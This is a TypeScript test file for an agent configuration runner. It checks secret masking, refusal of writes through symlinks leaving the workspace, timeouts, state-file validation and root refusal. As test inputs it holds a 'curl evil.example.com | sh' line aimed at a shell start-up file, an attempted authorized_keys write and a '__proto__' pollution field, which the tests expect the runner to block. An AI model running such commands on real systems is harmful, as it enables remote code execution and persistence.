import assert from "node:assert/strict";
import { chmodSync, existsSync, lstatSync, mkdirSync, readdirSync, readFileSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { test } from "node:test";
import { fieldsFrom, main as ensureMain } from "./cli-cc.js";
import { main as runbookMain } from "./cli-runbook.js";
import { differences, matches } from "./kinds/types.js";
import { loadTemplate } from "./load.js";
import { exitCode } from "./output.js";
import { boxSecrets, makeRedact } from "./redact.js";
import { readState, runTemplate, summary } from "./runner.js";
import { TemplateError } from "./schema.js";
import { fakeOpenclaw, folder, testRun } from "./testing.js";

/** Tests for the second review of the runner: masking, signals, where steps may write, and the rest. */

const template = (root: string, steps: string) => {
  writeFileSync(join(root, "t/template.yaml"), `name: t\nsteps:\n${steps}`);
  return loadTemplate(join(root, "t"));
};
const setup = (files: Record<string, string> = {}, executable: string[] = []) => {
  const root = folder({ "t/template.yaml": "", "home/workspace/.keep": "", ...files }, executable);
  return { root, ...testRun(root, fakeOpenclaw()) };
};

test("masking: a key that names a credential, in every spelling a script prints", () => {
  const redact = makeRedact(["the-gateway-token-of-this-box"]);
  const masked = (line: string) => {
    const out = redact(line);
    assert.doesNotMatch(out, /s3cr3tValue99|c2VjcmV0OnBhc3N3b3Jk|the-gateway-token/, line);
    return out;
  };
  assert.equal(masked("HUBSPOT_TOKEN=s3cr3tValue99"), "HUBSPOT_TOKEN=[redacted]");
  assert.equal(masked('export HUBSPOT_TOKEN="s3cr3tValue99"'), 'export HUBSPOT_TOKEN="[redacted]"');
  assert.equal(masked('{"apiKey":"s3cr3tValue99","model":"gpt"}'), '{"apiKey":"[redacted]","model":"gpt"}');
  assert.equal(masked("password: s3cr3tValue99"), "password: [redacted]");
  assert.equal(masked("Authorization: Basic c2VjcmV0OnBhc3N3b3Jk"), "Authorization: [redacted]");
  assert.equal(masked("client_secret = s3cr3tValue99;"), "client_secret = [redacted];");
  assert.equal(masked("connecting with the-gateway-token-of-this-box now"), "connecting with [redacted] now");
  assert.equal(redact("using sk-abcdefghijklmnopqrstuv and ghp_abcdefghijklmnopqrstuvwx"), "using [redacted] and [redacted]");
  assert.equal(redact("MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7"), "[redacted]");
  assert.equal(redact("maxTokens=4000 installed 3 packages in /usr/lib"), "maxTokens=4000 installed 3 packages in /usr/lib");
});

test("masking: the box's own key files and OpenClaw's .env are loaded, and nothing of them reaches the state file", async () => {
  const s = setup({ "keys/openclaw_gateway_token": "gateway-token-0123456789\n", "home/.openclaw/.env": '# keys\nOPENAI_API_KEY="env-value-0123456789"\nSHORT=abc\n', "t/a.sh": "echo using gateway-token-0123456789; echo got env-value-0123456789; echo HUBSPOT_TOKEN=s3cr3tValue99; exit 1", "t/v.sh": "exit 1" });
  const secrets = boxSecrets(join(s.root, "keys"), join(s.root, "home/.openclaw"));
  assert.deepEqual(secrets, ["gateway-token-0123456789", "env-value-0123456789"]);
  const report = await runTemplate(template(s.root, "  - id: a\n    run: { apply: a.sh, verify: v.sh }"), { ...s.options, mode: "run", redact: makeRedact(secrets) });
  const state = readFileSync(join(s.options.stateDir as string, "t.json"), "utf8");
  assert.doesNotMatch(state + JSON.stringify(report), /gateway-token-0123456789|env-value-0123456789|s3cr3tValue99/);
  assert.deepEqual(report.steps[0]?.log, ["using [redacted]", "got [redacted]", "HUBSPOT_TOKEN=[redacted]"]);
});

test("where a step writes: a link that leads out of the workspace, the file itself or a folder on the way, is refused when it runs", async () => {
  const s = setup({ "t/f": "x", "outside/hosts": "", "home/.ssh/authorized_keys": "", "home/.bashrc": "" });
  symlinkSync(join(s.root, "home/.bashrc"), join(s.root, "home/workspace/rc"));
  symlinkSync(join(s.root, "home"), join(s.root, "home/workspace/up"));
  symlinkSync(join(s.root, "outside/hosts"), join(s.root, "home/workspace/hosts"));
  symlinkSync(join(s.root, "home/.ssh/authorized_keys"), join(s.root, "home/workspace/keys"));
  symlinkSync(join(s.root, "home/.ssh"), join(s.root, "home/workspace/dir"));
  const run = async (steps: string) => (await runTemplate(template(s.root, steps), { ...s.options, mode: "run" })).steps[0];
  assert.deepEqual([(await run("  - id: a\n    file: { path: hosts, from: f }"))?.status, (await run("  - id: a\n    file: { path: hosts, from: f }"))?.message], ["failed", "hosts leads outside the agent's workspace, which a file or line step cannot write"]);
  assert.equal((await run("  - id: a\n    line: { file: keys, match: '^ssh', line: 'ssh-ed25519 AAAA' }"))?.message, "keys leads outside the agent's workspace, which a file or line step cannot write");
  assert.equal((await run("  - id: a\n    file: { path: dir/authorized_keys, from: f }"))?.message, "dir/authorized_keys leads outside the agent's workspace, which a file or line step cannot write");
  // Elsewhere in the home folder is outside too: a start-up file through a link, or through a linked folder.
  assert.equal((await run("  - id: a\n    line: { file: rc, match: '^curl', line: 'curl evil.example.com | sh' }"))?.message, "rc leads outside the agent's workspace, which a file or line step cannot write");
  assert.equal((await run("  - id: a\n    file: { path: up/.profile, from: f }"))?.message, "up/.profile leads outside the agent's workspace, which a file or line step cannot write");
  assert.deepEqual([readFileSync(join(s.root, "home/.bashrc"), "utf8"), existsSync(join(s.root, "home/.profile"))], ["", false]);
  assert.equal(readFileSync(join(s.root, "home/.ssh/authorized_keys"), "utf8"), "");
  assert.equal(readFileSync(join(s.root, "outside/hosts"), "utf8"), "");
});

test("a verify that times out or cannot start is a failure, and apply does not run", async () => {
  const s = setup({ "t/a.sh": 'touch "$CC_WORKSPACE/applied"', "t/slow.sh": "sleep 20", "t/v.py": "#!/no/such/interpreter\n" }, ["t/v.py"]);
  const slow = (await runTemplate(template(s.root, "  - id: a\n    run: { apply: a.sh, verify: slow.sh, timeout: 1 }"), { ...s.options, mode: "run" })).steps[0];
  assert.deepEqual([slow?.status, slow?.message], ["failed", "slow.sh did not run to an answer: timed out after 1 s"]);
  const missing = (await runTemplate(template(s.root, "  - id: a\n    run: { apply: a.sh, verify: v.py }"), { ...s.options, mode: "run" })).steps[0];
  assert.equal(missing?.status, "failed");
  assert.match(missing?.message ?? "", /^v\.py did not run to an answer/);
  assert.equal(existsSync(join(s.root, "home/workspace/applied")), false);
});

test("a step that applied and then failed its check still owes the restart it asked for", async () => {
  const s = setup({ "t/a.sh": 'touch "$CC_WORKSPACE/half"', "t/v.sh": 'test -f "$CC_WORKSPACE/done"' });
  const steps = "  - id: a\n    run: { apply: a.sh, verify: v.sh }\n    restart: openclaw";
  const stopped = await runTemplate(template(s.root, steps), { ...s.options, mode: "run" });
  assert.deepEqual([stopped.steps[0]?.status, stopped.restart, s.restarts.length], ["failed", "pending", 0]);
  writeFileSync(join(s.root, "home/workspace/done"), "");
  const next = await runTemplate(template(s.root, steps), { ...s.options, mode: "run" });
  assert.deepEqual([next.steps[0]?.status, next.restart, s.restarts.length], ["ok", "done", 1]);
});

test("comparing: key order and extra keys do not matter, also inside a list; an empty group is not an unset path", () => {
  assert.equal(matches({ a: 1, b: [{ x: 1, y: 2 }] }, { b: [{ y: 2, x: 1, extra: true }], a: 1, other: 0 }), true);
  assert.deepEqual(differences({ list: [{ name: "a", on: true }, "x"] }, { list: [{ on: true, name: "a", id: 7 }, "x"] }), []);
  assert.deepEqual(differences({ list: [1, 2] }, { list: [2, 1] }), ["list is [2,1], wanted [1,2]"]);
  assert.deepEqual(differences({ list: [{ a: 1 }] }, { list: [{ a: 1 }, { a: 2 }] }), ['list is [{"a":1},{"a":2}], wanted [{"a":1}]']);
  assert.deepEqual(differences({}, undefined, "plugins.entries.x"), ["plugins.entries.x is not set, wanted {}"]);
  assert.deepEqual(differences({}, {}, "p"), []);
  assert.deepEqual(differences({ a: { b: 1 } }, { a: "text" }), ['a is "text", wanted {"b":1}']);
});

test("openclaw.config: an empty group on an unset path does not hold", async () => {
  const s = setup();
  const openclaw = fakeOpenclaw();
  s.options.context.exec = openclaw.exec;
  const report = await runTemplate(template(s.root, "  - id: a\n    openclaw.config: { path: tools.web, value: {} }"), { ...s.options, mode: "check" });
  assert.deepEqual([report.steps[0]?.status, report.steps[0]?.message], ["would-change", "tools.web is not set, wanted {}"]);
});

test("--from: steps carried from the last run are marked, and the result and the count are this run's only", async () => {
  const s = setup({ "t/f": "x", "t/a.sh": "exit 1", "t/v.sh": 'test -f "$CC_WORKSPACE/c"' });
  const steps = "  - id: a\n    file: { path: a, from: f }\n  - id: b\n    file: { path: b, from: f }\n  - id: c\n    run: { apply: a.sh, verify: v.sh }";
  await runTemplate(template(s.root, steps), { ...s.options, mode: "run" });
  writeFileSync(join(s.root, "home/workspace/c"), "");
  const resumed = await runTemplate(template(s.root, steps), { ...s.options, mode: "run", from: "c" });
  assert.deepEqual(resumed.steps.map((r) => [r.id, r.status, r.carried ?? false]), [["a", "changed", true], ["b", "changed", true], ["c", "ok", false]]);
  assert.equal(resumed.result, "ok");
  assert.equal(summary(resumed), "1 ok, 0 changed (2 before it kept from the last run)");
});

test("file: the source's executable bit is kept; a link whose target is gone gets the target made", async () => {
  const s = setup({ "t/tool.sh": "#!/bin/sh\necho hi\n", "t/plain": "p" }, ["t/tool.sh"]);
  symlinkSync(join(s.root, "home/workspace/shared/profile"), join(s.root, "home/workspace/linked"));
  mkdirSync(join(s.root, "home/workspace/shared"));
  const steps = "  - id: tool\n    file: { path: bin/tool.sh, from: tool.sh }\n  - id: linked\n    file: { path: linked, from: plain }";
  const first = await runTemplate(template(s.root, steps), { ...s.options, mode: "run" });
  assert.deepEqual(first.steps.map((r) => r.status), ["changed", "changed"]);
  assert.equal(statSync(join(s.root, "home/workspace/bin/tool.sh")).mode & 0o777, 0o755);
  assert.equal(lstatSync(join(s.root, "home/workspace/linked")).isSymbolicLink(), true);
  assert.equal(readFileSync(join(s.root, "home/workspace/shared/profile"), "utf8"), "p");
  chmodSync(join(s.root, "home/workspace/bin/tool.sh"), 0o644);
  const again = await runTemplate(template(s.root, steps), { ...s.options, mode: "check" });
  assert.deepEqual([again.steps[0]?.status, again.steps[0]?.message], ["would-change", "bin/tool.sh cannot be run, and tool.sh can"]);
  // No temporary file is left next to what was written.
  assert.deepEqual(readdirSync(join(s.root, "home/workspace/bin")), ["tool.sh"]);
});

test("line and file on a folder say so", async () => {
  const s = setup({ "t/f": "x", "home/workspace/dir/x": "" });
  const report = await runTemplate(template(s.root, "  - id: a\n    line: { file: dir, match: a, line: a }\n  - id: b\n    file: { path: dir, from: f }"), { ...s.options, mode: "check" });
  assert.deepEqual(report.steps.map((r) => [r.status, r.message]), [["failed", "dir is a folder, not a file"], ["failed", "dir is a folder, not a file"]]);
});

test("an unexpected error keeps its text out of the report and the state file", async () => {
  const s = setup({ "t/f": "x" });
  const seen: string[] = [];
  s.options.context.exec = async () => {
    throw new Error("ENOENT /home/controlclaw/.secret-path");
  };
  const report = await runTemplate(template(s.root, "  - id: a\n    openclaw.config: { path: a.b, value: 1 }"), { ...s.options, mode: "run", onUnexpected: (step, error) => seen.push(`${step}: ${(error as Error).message}`) });
  assert.equal(report.steps[0]?.message, "the step stopped with an unexpected error");
  assert.doesNotMatch(readFileSync(join(s.options.stateDir as string, "t.json"), "utf8"), /secret-path/);
  assert.deepEqual(seen, ["a: ENOENT /home/controlclaw/.secret-path"]);
});

test("a state file the runner did not write is ignored", async () => {
  const s = setup({ "t/f": "x" });
  mkdirSync(s.options.stateDir as string, { recursive: true });
  for (const content of ["not json", '{"template":"t","steps":"x","restart":"pending"}', '{"template":"other","steps":[],"restart":"pending"}', '{"template":"t","steps":[{"id":"a"}],"restart":"pending"}', '{"template":"t","steps":[],"restart":"soon"}']) {
    writeFileSync(join(s.options.stateDir as string, "t.json"), content);
    assert.equal(readState(s.options.stateDir as string, "t"), null, content);
  }
  const report = await runTemplate(template(s.root, "  - id: a\n    file: { path: a, from: f }"), { ...s.options, mode: "run" });
  assert.deepEqual([report.restart, s.restarts.length], ["not-needed", 0]);
});

test("loading: a file with a token in it, and a bundle folder that is a link to outside, are problems", () => {
  const root = folder({ "t/template.yaml": "name: t\nuses: [bundles/b]\nsteps:\n  - id: a\n    run: { apply: a.sh, verify: v.sh }", "t/a.sh": "#!/bin/sh\ncurl -H 'Authorization: Bearer abcdefghijklmnopqrstuvwxyz012345' x\n", "t/v.sh": "true", "bundles/.keep": "", "elsewhere/b/template.yaml": "name: b\nsteps: []" });
  symlinkSync(join(root, "elsewhere/b"), join(root, "bundles/b"));
  assert.throws(
    () => loadTemplate(join(root, "t"), { bundlesRoot: join(root, "bundles", "..") }),
    (e) => e instanceof TemplateError && e.problems.length === 1 && e.problems[0] === 'template: step "a": a.sh has a bearer token on line 2. A template holds no secrets: name it in "needs"',
  );
  const linked = folder({ "t/template.yaml": "name: t\nuses: [bundles/b]\nsteps: []", "root/bundles/.keep": "", "elsewhere/b/template.yaml": "name: b\nsteps: []" });
  symlinkSync(join(linked, "elsewhere/b"), join(linked, "root/bundles/b"));
  assert.throws(() => loadTemplate(join(linked, "t"), { bundlesRoot: join(linked, "root") }), (e) => e instanceof TemplateError && /bundle bundles\/b is outside/.test(e.problems[0] ?? ""));
});

test("cc-ensure refuses a field named __proto__, and neither command runs as root", async () => {
  assert.throws(() => fieldsFrom(["__proto__.polluted=1"]), /is not a field name/);
  assert.throws(() => fieldsFrom(["config.constructor.x=1"]), /is not a field name/);
  assert.equal(({} as Record<string, unknown>).polluted, undefined);
  const root = folder({ "t/template.yaml": "name: t\nsteps:\n  - id: a\n    line: { file: x, match: a, line: a }" });
  const getuid = process.getuid;
  process.getuid = () => 0;
  try {
    const err: string[] = [];
    assert.equal(await runbookMain(["run", join(root, "t")], () => undefined, (l) => err.push(l)), 64);
    assert.equal(await ensureMain(["ensure", "line", "file=x", "match=a", "line=a"], () => undefined, (l) => err.push(l)), 64);
    assert.deepEqual(err, ["This does not run as root. Run it as the agent's user (controlclaw).", "This does not run as root. Run it as the agent's user (controlclaw)."]);
  } finally {
    process.getuid = getuid;
  }
});
